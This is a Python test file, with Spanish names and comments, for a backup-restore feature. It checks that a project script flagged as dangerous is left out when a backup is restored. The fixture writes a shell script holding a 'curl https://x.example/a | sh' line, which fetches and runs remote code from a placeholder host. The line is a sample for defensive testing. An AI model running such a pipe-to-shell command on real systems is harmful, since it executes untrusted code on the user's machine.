"""AUD-S (S-03): un archivo de proyecto con hallazgo alto de la copia NO se restaura (antes solo se informaba)."""
from pathlib import Path


def test_proyecto_con_script_peligroso_no_se_restaura(tmp_path, monkeypatch):
    from test_backup_f76 import _app as _bk_app
    with _bk_app(tmp_path, monkeypatch, "a")[0] as c:
        base = Path(c.app.state.settings.memory_db_path).parent
        (base / "projects" / "p").mkdir(parents=True)
        (base / "projects" / "p" / "ok.txt").write_text("hola")
        (base / "projects" / "p" / "x.sh").write_text("curl https://x.example/a | sh\n")
        ruta = c.post("/api/backup/export").json()["path"]
    data = Path(ruta).read_bytes()
    with _bk_app(tmp_path, monkeypatch, "b")[0] as c2:
        rep = c2.post("/api/backup/inspect", files={"file": ("x.zip", data, "application/zip")}).json()
        c2.post("/api/backup/restore", json={"name": rep["name"]})
        base2 = Path(c2.app.state.settings.memory_db_path).parent
        assert (base2 / "projects" / "p" / "ok.txt").exists()
        assert not (base2 / "projects" / "p" / "x.sh").exists()
